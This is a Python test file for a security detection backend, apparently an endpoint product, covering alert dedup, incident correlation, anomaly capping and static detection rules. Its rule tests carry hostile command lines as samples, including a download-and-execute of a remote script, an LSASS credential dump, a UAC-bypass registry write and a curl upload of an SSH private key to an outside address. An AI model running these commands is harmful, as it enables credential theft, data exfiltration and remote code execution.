"""Regression tests for brain noise reduction, dedup, correlation and rules.

These tests use pure helpers and fake DB sessions so they run without
PostgreSQL/Redis. They cover the positive and negative cases requested in the
brain detection audit.
"""
from datetime import datetime, timedelta, timezone
from types import SimpleNamespace

import pytest

from app.database.models import Alert, Incident, IncidentAlert
from app.rules import rule_definitions as rd
from app.rules.rule_definitions import rule_catalog
from app.services.alert_dedup import aggregate_alert, dedup_key_for
from app.services.anomaly_engine import AnomalyEngine
from app.services.anomaly_policy import is_capacity_only
from app.services.alert_policy import should_skip_high_prevalence_context
from app.services.detection_quality import assess_event_evidence, apply_evidence_penalty
from app.services.execution_trust import is_dev_runtime_event, should_skip_dev_runtime
from app.services.incident_correlation import (
    alerts_are_related,
    correlate_alert_incidents,
    relation_reasons,
)
from app.services.suppressions import validate_suppression_scope


class _Res:
    def __init__(self, items=None):
        self._items = list(items or [])

    def scalars(self):
        return self

    def first(self):
        return self._items[0] if self._items else None

    def all(self):
        return list(self._items)


class _FakeDB:
    def __init__(self, results=None):
        self._results = list(results or [])
        self.added = []
        self.commits = 0
        self.flushes = 0

    async def execute(self, *args, **kwargs):
        if self._results:
            return self._results.pop(0)
        return _Res()

    def add(self, obj):
        self.added.append(obj)
        if isinstance(obj, Incident) and getattr(obj, "id", None) is None:
            obj.id = 9001

    async def flush(self):
        self.flushes += 1

    async def commit(self):
        self.commits += 1

    async def rollback(self):
        pass


async def _async_false(*args, **kwargs):
    return False


def test_workerd_runtime_context_positive_and_negative():
    benign = SimpleNamespace(
        process_name="workerd.exe",
        process_path=r"C:\Users\alice\proj\node_modules\workerd\bin\workerd.exe",
        parent_process_name="node.exe",
        user="alice",
        command_line="workerd serve",
    )
    assert is_dev_runtime_event(benign) is True
    assert should_skip_dev_runtime("AEGIS-S004", benign) is True

    temp = SimpleNamespace(**{**vars(benign), "process_path": r"C:\Users\alice\AppData\Local\Temp\node_modules\workerd.exe"})
    assert is_dev_runtime_event(temp) is False
    assert should_skip_dev_runtime("AEGIS-S004", temp) is False

    system_user = SimpleNamespace(**{**vars(benign), "user": "SYSTEM"})
    assert is_dev_runtime_event(system_user) is False

    abuse = SimpleNamespace(**{**vars(benign), "command_line": "workerd.exe -enc http://203.0.113.9/a"})
    assert is_dev_runtime_event(abuse) is True
    assert should_skip_dev_runtime("AEGIS-S004", abuse) is False

    foreign_parent = SimpleNamespace(**{**vars(benign), "parent_process_name": "winword.exe"})
    assert is_dev_runtime_event(foreign_parent) is False


@pytest.mark.asyncio
async def test_workerd_node_modules_is_not_high_and_temp_path_is_capped():
    from app.api.schemas.common import EventSchema
    from app.rules.heuristic_engine import HeuristicEngine

    engine = HeuristicEngine()
    benign = EventSchema(
        agent_id="00000000-0000-0000-0000-000000000001",
        timestamp=datetime.now(timezone.utc),
        event_type="PROCESS_CREATED",
        process_name="workerd.exe",
        process_path=r"C:\Users\alice\proj\node_modules\workerd\bin\workerd.exe",
        parent_process_name="node.exe",
        command_line="workerd serve",
    )
    result = await engine.analyze(benign)
    assert result.severity != "HIGH"
    assert not (result.is_threat and result.severity == "HIGH")

    temp_event = EventSchema(
        agent_id="00000000-0000-0000-0000-000000000001",
        timestamp=datetime.now(timezone.utc),
        event_type="PROCESS_CREATED",
        process_name="workerd.exe",
        process_path=r"C:\Users\alice\AppData\Local\Temp\workerd.exe",
        command_line="workerd serve",
    )
    capped = await engine.analyze(temp_event)
    assert capped.is_threat is True
    assert capped.severity == "MEDIUM"


def test_high_prevalence_context_requires_signature_and_no_abuse():
    signed_event = SimpleNamespace(
        process_name="powershell.exe", process_path=r"C:\Program Files\App\powershell.exe",
        command_line="powershell -Command Get-Process", signature="authenticode-trusted",
    )
    rule = SimpleNamespace(confidence="low")
    ctx = {"prevalence": {"seen_count": 10}}
    assert should_skip_high_prevalence_context("AEGIS-S009", rule, signed_event, ctx) is True
    assert should_skip_high_prevalence_context(
        "AEGIS-S009", rule, signed_event, {"prevalence": {"seen_count": 4}},
    ) is False
    unsigned = SimpleNamespace(**{**vars(signed_event), "signature": None})
    assert should_skip_high_prevalence_context("AEGIS-S009", rule, unsigned, ctx) is False
    abuse = SimpleNamespace(**{**vars(signed_event), "command_line": "powershell -enc SQBFAFgA"})
    assert should_skip_high_prevalence_context("AEGIS-S009", rule, abuse, ctx) is False
    fact_rule = SimpleNamespace(confidence="high")
    assert should_skip_high_prevalence_context("AEGIS-S007", fact_rule, signed_event, ctx) is False


def test_capacity_only_below_absolute_threshold():
    engine = AnomalyEngine(min_samples=20, threshold=2.0,
                           absolute_thresholds={"cpu": 85.0, "ram": 90.0})
    history = [10.0 + (i % 3) for i in range(25)]
    cpu, _ = engine._evaluate(history, "cpu_usage", 34.0)
    ram, _ = engine._evaluate(history, "ram_usage", 83.0)
    assert cpu is not None and cpu["meets_absolute_threshold"] is False
    assert ram is not None and ram["meets_absolute_threshold"] is False
    assert is_capacity_only(cpu) is True
    assert is_capacity_only(ram) is True
    assert is_capacity_only({"meets_absolute_threshold": True}) is False
    assert is_capacity_only({}) is False


@pytest.mark.asyncio
async def test_capacity_only_anomaly_does_not_create_alert_without_corroboration(monkeypatch):
    from app.database.models import Alert
    from app.services import telemetry_service as ts
    import app.services.anomaly_engine as ae

    async def fake_analyze(agent_id, metrics, **kwargs):
        return [{
            "metric": "ram_usage", "value": 83.0, "z_score": 4.1,
            "threshold": 3.0, "severity": "HIGH", "persistence": 2,
            "meets_absolute_threshold": False, "capacity_only": True,
            "absolute_threshold": 90.0,
            "baseline": {"median": 60.0, "mad": 2.0, "samples": 20},
            "summary": "High ram_usage detected",
        }]

    monkeypatch.setattr(ae.anomaly_engine, "analyze", fake_analyze)
    monkeypatch.setattr(ts, "_skip_new_alert", _async_false)
    db = _FakeDB()
    await ts.process_telemetry(db, "agent-1", {
        "event_type": "METRICS_REPORT",
        "timestamp": datetime.now(timezone.utc),
        "ram_usage": 83.0,
        "processes": [
            {"name": "freebuff.exe", "pid": 310, "memory_percent": 83.0},
            {"name": "SamSM.exe", "pid": 311, "memory_percent": 20.0},
            {"name": "esbuild.exe", "pid": 312, "cpu_percent": 34.0},
        ],
    })
    alerts = [obj for obj in db.added if isinstance(obj, Alert)]
    assert [a for a in alerts if a.event_type == "statistical_anomaly"] == []


@pytest.mark.asyncio
async def test_capacity_only_corroborated_anomaly_is_capped_at_medium(monkeypatch):
    from app.database.models import Alert
    from app.services import telemetry_service as ts
    import app.services.anomaly_engine as ae

    async def fake_analyze(agent_id, metrics, **kwargs):
        return [{
            "metric": "ram_usage", "value": 83.0, "z_score": 4.1,
            "threshold": 3.0, "severity": "HIGH", "persistence": 2,
            "meets_absolute_threshold": False, "capacity_only": True,
            "absolute_threshold": 90.0,
            "baseline": {"median": 60.0, "mad": 2.0, "samples": 20},
            "summary": "High ram_usage detected",
        }]

    monkeypatch.setattr(ae.anomaly_engine, "analyze", fake_analyze)
    monkeypatch.setattr(ts, "_skip_new_alert", _async_false)
    db = _FakeDB()
    await ts.process_telemetry(db, "agent-1", {
        "event_type": "METRICS_REPORT",
        "timestamp": datetime.now(timezone.utc),
        "ram_usage": 83.0,
        "processes": [
            {"name": "freebuff.exe", "pid": 310, "memory_percent": 83.0},
            {"name": "certutil.exe", "pid": 999, "path": r"C:\Users\alice\Downloads\certutil.exe"},
        ],
    })
    alerts = [obj for obj in db.added if isinstance(obj, Alert)
              and obj.event_type == "statistical_anomaly"]
    assert len(alerts) == 1
    alert = alerts[0]
    assert alert.severity == "MEDIUM"
    assert alert.evidence["capacity_only"] is True
    assert alert.evidence["capacity_corroboration"]
    assert alert.process_name == "freebuff.exe"


@pytest.mark.asyncio
async def test_alert_dedup_aggregates_seen_count_occurrences_and_escalation():
    now = datetime.now(timezone.utc)
    key = dedup_key_for("rule", "agent-1", "svchost.exe", rule_id="AEGIS-S004", file_hash="abcd")
    existing = Alert(
        id=1, agent_id="agent-1", severity="MEDIUM", process_name="svchost.exe",
        event_type="PROCESS_CREATED", timestamp=now - timedelta(minutes=10),
        description="first", evidence={"rule_ids": ["AEGIS-S004"]},
    )
    existing.seen_count = 1
    existing.first_seen = now - timedelta(minutes=10)
    existing.last_seen = now - timedelta(minutes=5)
    existing.dedup_key = key
    incoming = Alert(
        agent_id="agent-1", severity="HIGH", process_name="svchost.exe",
        event_type="PROCESS_CREATED", pid=42,
        description="second and longer description",
        evidence={"rule_ids": ["AEGIS-S007"], "command_line": "svchost -enc abc"},
    )
    db = _FakeDB(results=[_Res([existing])])
    merged, aggregated = await aggregate_alert(db, "agent-1", incoming, key, timestamp=now)
    assert aggregated is True
    assert merged is existing
    assert existing.seen_count == 2
    assert existing.first_seen == now - timedelta(minutes=10)
    assert existing.last_seen == now
    assert existing.severity == "HIGH"
    assert existing.evidence["occurrences_count"] == 2
    assert len(existing.evidence["occurrences"]) == 1
    assert existing.evidence["dedup"]["seen_count"] == 2
    assert existing.evidence["dedup"]["key"] == key
    assert set(existing.evidence["rule_ids"]) == {"AEGIS-S004", "AEGIS-S007"}

    # Keys must be stable and must separate agent, hash, rule and metric.
    assert dedup_key_for("rule", "agent-1", "svchost.exe", rule_id="AEGIS-S004", file_hash="abcd") == key
    assert key != dedup_key_for("rule", "agent-1", "svchost.exe", rule_id="AEGIS-S004", file_hash="ffff")
    assert key != dedup_key_for("rule", "agent-2", "svchost.exe", rule_id="AEGIS-S004", file_hash="abcd")
    assert dedup_key_for("anomaly", "agent-1", "freebuff.exe", metric="ram_usage") != \
        dedup_key_for("anomaly", "agent-1", "freebuff.exe", metric="cpu_usage")


@pytest.mark.asyncio
async def test_alert_dedup_does_not_aggregate_other_agent_or_unresolved_only():
    now = datetime.now(timezone.utc)
    key = dedup_key_for("rule", "agent-1", "x.exe", rule_id="AEGIS-S004", file_hash="-")
    incoming = Alert(agent_id="agent-1", severity="MEDIUM", process_name="x.exe",
                     event_type="PROCESS_CREATED", timestamp=now, description="x",
                     evidence={})
    db = _FakeDB(results=[_Res([])])
    result, aggregated = await aggregate_alert(db, "agent-1", incoming, key, timestamp=now)
    assert aggregated is False
    assert result is incoming
    assert incoming.seen_count == 1
    assert incoming.dedup_key == key
    assert incoming.first_seen == now and incoming.last_seen == now


def test_incident_correlation_window_and_identity_rules():
    now = datetime.now(timezone.utc)
    a = SimpleNamespace(
        agent_id="agent-1", severity="HIGH", process_name="powershell.exe",
        parent_process_name="winword.exe", pid=200, parent_pid=100,
        timestamp=now, evidence={"user": "alice"},
    )
    b = SimpleNamespace(
        agent_id="agent-1", severity="MEDIUM", process_name="cmd.exe",
        parent_process_name="explorer.exe", pid=300, parent_pid=400,
        timestamp=now + timedelta(minutes=10), evidence={"user": "alice"},
    )
    assert alerts_are_related(a, b, 30) is True
    assert "same-host-user" in relation_reasons(a, b, 30)
    far = SimpleNamespace(**{**vars(b), "timestamp": now + timedelta(minutes=31)})
    assert alerts_are_related(a, far, 30) is False
    other_agent = SimpleNamespace(**{**vars(b), "agent_id": "agent-2"})
    assert alerts_are_related(a, other_agent, 30) is False
    system_pair = SimpleNamespace(**{**vars(a), "evidence": {"user": "SYSTEM"}})
    other_system = SimpleNamespace(**{**vars(b), "evidence": {"user": "SYSTEM"}})
    # Different process tree and no non-system user: not related.
    assert alerts_are_related(system_pair, other_system, 30) is False


@pytest.mark.asyncio
async def test_incident_correlation_single_alert_is_not_grouped():
    now = datetime.now(timezone.utc)
    alert = Alert(
        id=1, agent_id="agent-1", severity="HIGH", process_name="powershell.exe",
        event_type="PROCESS_CREATED", timestamp=now, description="x",
        evidence={"user": "alice"},
    )
    db = _FakeDB(results=[
        _Res([]),      # no existing IncidentAlert for alert 1
        _Res([]),      # no candidate alerts in window
    ])
    touched = await correlate_alert_incidents(db, [alert])
    assert touched == []
    assert db.commits == 0
    assert not any(isinstance(obj, Incident) for obj in db.added)


@pytest.mark.asyncio
async def test_incident_correlation_cluster_creates_incident_and_links_both_alerts():
    now = datetime.now(timezone.utc)
    alert = Alert(
        id=1, agent_id="agent-1", severity="HIGH", process_name="powershell.exe",
        parent_process_name="cmd.exe", pid=200, parent_pid=100,
        event_type="PROCESS_CREATED", timestamp=now, description="x",
        evidence={"user": "alice"},
    )
    other = Alert(
        id=2, agent_id="agent-1", severity="MEDIUM", process_name="cmd.exe",
        parent_process_name="explorer.exe", pid=100, parent_pid=50,
        event_type="PROCESS_CREATED", timestamp=now + timedelta(minutes=5),
        description="y", evidence={"user": "alice"},
    )
    db = _FakeDB(results=[
        _Res([]),          # alert 1 not linked yet
        _Res([other]),     # candidate in 30-minute window
        _Res([]),          # no existing incident links
    ])
    touched = await correlate_alert_incidents(db, [alert])
    assert touched == [9001]
    assert db.commits == 1
    incidents = [obj for obj in db.added if isinstance(obj, Incident)]
    assert len(incidents) == 1
    assert incidents[0].severity == "HIGH"
    links = [obj for obj in db.added if isinstance(obj, IncidentAlert)]
    assert {link.alert_id for link in links} == {1, 2}
    assert all(link.incident_id == 9001 for link in links)


def test_quality_and_provenance_caps_missing_evidence():
    event = SimpleNamespace(
        event_type="PROCESS_CREATED", pid=0, process_path="",
        user=None, quality="degraded", provenance="polling",
    )
    assessment = assess_event_evidence(event)
    assert assessment["degraded"] is True
    assert "provenance_polling" in assessment["issues"]
    assert "missing_pid" in assessment["missing"]
    severity, confidence, impact = apply_evidence_penalty("HIGH", "high", assessment)
    assert severity == "MEDIUM"
    assert confidence == "low"
    assert any(item.startswith("severity_capped") for item in impact)

    weak = assess_event_evidence(SimpleNamespace(
        event_type="PROCESS_CREATED", pid=1, process_path="",
        user="",
    ))
    severity2, confidence2, _ = apply_evidence_penalty("HIGH", "high", weak)
    assert severity2 == "MEDIUM"  # 2 missing fields -> cap
    single = assess_event_evidence(SimpleNamespace(
        event_type="PROCESS_CREATED", pid=1, process_path=r"C:\x.exe", user="",
    ))
    severity3, confidence3, _ = apply_evidence_penalty("HIGH", "high", single)
    assert severity3 == "HIGH"
    assert confidence3 == "medium"
    # Never raises severity/confidence.
    clean = assess_event_evidence(SimpleNamespace(
        event_type="PROCESS_CREATED", pid=1, process_path=r"C:\x.exe", user="alice",
    ))
    assert apply_evidence_penalty("LOW", "low", clean) == ("LOW", "low", [])


def test_suppression_scope_validation_strict():
    assert validate_suppression_scope(
        {"parent": "node.exe", "path": r"C:\Users\alice\proj\node_modules\.bin\esbuild.exe",
         "hash": "a" * 64}, "AEGIS-S004")["parent_process_name"] == "node.exe"
    with pytest.raises(ValueError):
        validate_suppression_scope({}, "AEGIS-S004")
    with pytest.raises(ValueError):
        validate_suppression_scope({"path": r"C:\Users\*"}, "AEGIS-S004")
    with pytest.raises(ValueError):
        validate_suppression_scope({"path": r"C:\\"}, "AEGIS-S004")
    with pytest.raises(ValueError):
        validate_suppression_scope({"hash": "abc123"}, "AEGIS-S004")
    with pytest.raises(ValueError):
        validate_suppression_scope({"hostname": "host-*"}, "AEGIS-S004")
    with pytest.raises(ValueError):
        validate_suppression_scope({"unknown_key": "x"}, "AEGIS-S004")
    # Static rule suppression needs parent/path/hash or an exact host alone.
    assert validate_suppression_scope({"hostname": "host-1"}, "AEGIS-S004")


@pytest.mark.parametrize("fn_name,pos_name,pos_path,pos_cmd,neg_name,neg_cmd", [
    ("rule_download_execute", "powershell.exe", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
     r'powershell -c "IWR https://203.0.113.9/a.ps1 | IEX"', "curl.exe",
     r"curl.exe -s http://203.0.113.9/info -o out.bin"),
    ("rule_credential_dump", "procdump.exe", r"C:\Tools\procdump.exe",
     r"procdump.exe -ma lsass.exe lsass.dmp", "tasklist.exe",
     r"tasklist.exe | findstr lsass"),
    ("rule_service_creation", "sc.exe", r"C:\Windows\System32\sc.exe",
     r"sc.exe create EvilSvc binPath= C:\temp\x.exe", "sc.exe", r"sc.exe query wuauserv"),
    ("rule_system_binary_masquerade", "svchost.exe", r"C:\Users\u\Downloads\svchost.exe", "",
     "svchost.exe", r"C:\Windows\System32\svchost.exe"),
    ("rule_uac_bypass", "reg.exe", r"C:\Windows\System32\reg.exe",
     r"reg add HKCU\Software\Classes\ms-settings\shell\open\command /ve /d C:\temp\x.exe",
     "reg.exe", r"reg add HKCU\Software\Contoso\Settings /v Theme /d dark"),
    ("rule_lateral_remote_execution", "psexec.exe", r"C:\Tools\psexec.exe",
     r"psexec.exe \\fs01 -s cmd.exe", "mstsc.exe", r"mstsc.exe /v:fs01"),
    ("rule_browser_credential_access", "sqlite3.exe", r"C:\Tools\sqlite3.exe",
     "sqlite3.exe Cookies.sqlite 'select * from cookies'", "chrome.exe",
     "chrome.exe --profile-directory=Default"),
    ("rule_wmi_event_subscription", "powershell.exe", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
     "powershell Register-WmiEvent -Query 'select * from __InstanceCreationEvent'", "wmic.exe",
     "wmic OS get Caption"),
    ("rule_archive_sensitive_staging", "7z.exe", r"C:\Program Files\7-Zip\7z.exe",
     r"7z.exe a -p C:\temp\a.7z C:\Users\u\Documents", "7z.exe", r"7z.exe a project.zip C:\work\repo"),
    ("rule_http_sensitive_exfiltration", "curl.exe", r"C:\Windows\System32\curl.exe",
     r"curl.exe --upload-file C:\Users\u\.ssh\id_rsa https://203.0.113.9/u",
     "curl.exe", r"curl.exe --upload-file build.zip http://127.0.0.1:8080/u"),
])
def test_new_static_rules_positive_and_negative(fn_name, pos_name, pos_path, pos_cmd,
                                                neg_name, neg_cmd):
    rule_fn = getattr(rd, fn_name)
    positive = rule_fn(SimpleNamespace(
        process_name=pos_name, process_path=pos_path, command_line=pos_cmd,
    ))
    assert positive.triggered is True, fn_name
    negative = rule_fn(SimpleNamespace(
        process_name=neg_name, process_path="", command_line=neg_cmd,
    ))
    assert negative.triggered is False, fn_name


def test_rule_catalog_contains_enriched_metadata_for_new_rules():
    catalog = {item["id"]: item for item in rule_catalog()}
    for rule_id in [f"AEGIS-S0{n}" for n in range(23, 33)]:
        entry = catalog[rule_id]
        for field in ("id", "name", "tactic", "technique_id", "sub_technique",
                      "severity", "confidence", "conditions", "false_positive_notes",
                      "test_cases"):
            assert entry.get(field), (rule_id, field)
        assert entry["false_positive_notes"]
        assert len(entry["test_cases"]) >= 2
